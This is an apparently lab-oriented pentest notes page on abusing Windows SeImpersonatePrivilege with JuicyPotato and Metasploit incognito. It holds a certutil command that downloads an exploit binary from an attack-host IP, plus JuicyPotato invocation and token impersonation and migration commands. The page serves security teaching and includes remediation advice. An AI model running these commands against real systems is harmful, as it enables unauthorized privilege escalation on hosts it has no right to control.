---
description: Identify and exploit SeImpersonatePrivilege for Windows local privilege escalation in compatible lab targets.
icon: user-secret
tags:
  - seimpersonateprivilege
  - juicy-potato
  - incognito
  - windows-token-abuse
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# SeImpersonatePrivilege

`SeImpersonatePrivilege` allows a process to impersonate another user's token. On compatible Windows targets, this privilege can be abused to obtain a highly privileged session.

## Detection

```powershell
whoami /priv
```

<figure><img src="../../.gitbook/assets/image (1145).png" alt="SeImpersonatePrivilege shown in whoami /priv"><figcaption></figcaption></figure>

## Choose the Right Technique

Different Windows versions need different approaches. Treat this as a compatibility check, not a one-command exploit.

| Tool family | Usually relevant for | Notes |
|---|---|---|
| JuicyPotato | Older Windows Server builds before newer DCOM hardening. | Needs a compatible CLSID and local COM behavior. |
| RoguePotato / RemotePotato-style paths | Environments where NTLM relay or resolver tricks are in scope. | Validate network assumptions first. |
| PrintSpoofer | Older targets where the Print Spooler path is exposed and compatible. | Patch level matters heavily. |
| GodPotato / SweetPotato variants | Lab targets with compatible named pipe/RPC behavior. | Test against exact OS build. |

## Manual Validation with JuicyPotato

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

Serve the binaries from the attack host:

```bash
python3 -m http.server 8080
```

Download the authorized tool on the target:

```cmd
certutil.exe -f -urlcache -split http://10.10.14.10:8080/JP.exe JP.exe
```

<figure><img src="../../.gitbook/assets/{7A5EA247-6705-4AE6-9179-CC05D7C19D62}.png" alt="JuicyPotato and netcat transferred to the target"><figcaption></figcaption></figure>

Run a harmless validation command first:

```cmd
JP.exe -t * -l 1337 -p C:\Windows\System32\cmd.exe -a "/c whoami > C:\Windows\Temp\impersonate-check.txt"
type C:\Windows\Temp\impersonate-check.txt
```

If validation succeeds, replace the action with the scoped payload for the lab or assessment.

## Common Checks

```cmd
whoami /priv
systeminfo
net start spooler
```

<figure><img src="../../.gitbook/assets/image (1146).png" alt="Privileged shell obtained through JuicyPotato" width="563"><figcaption></figcaption></figure>

## Metasploit Incognito Variant

```text
load incognito
list_tokens -u
```

<figure><img src="../../.gitbook/assets/image (613).png" alt="Listing tokens with Incognito"><figcaption></figcaption></figure>

```text
impersonate_token "ATTACKDEFENSE/Administrator"
```

<figure><img src="../../.gitbook/assets/image (614).png" alt="Impersonating an administrator token"><figcaption></figcaption></figure>

Migrate into a suitable process:

```text
pgrep explorer
migrate 3512
getprivs
```

<figure><img src="../../.gitbook/assets/image (615).png" alt="Migrating into explorer process"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (616).png" alt="Privileges after token impersonation" width="563"><figcaption></figcaption></figure>

## Key Points

* Confirm that the privilege is present and enabled.
* The exploit path depends heavily on Windows version and local restrictions.
* If the host is modern and patched, move to service, scheduled task, or credential paths before burning time.
* Remediate by limiting services that expose impersonation paths and keeping hosts patched.
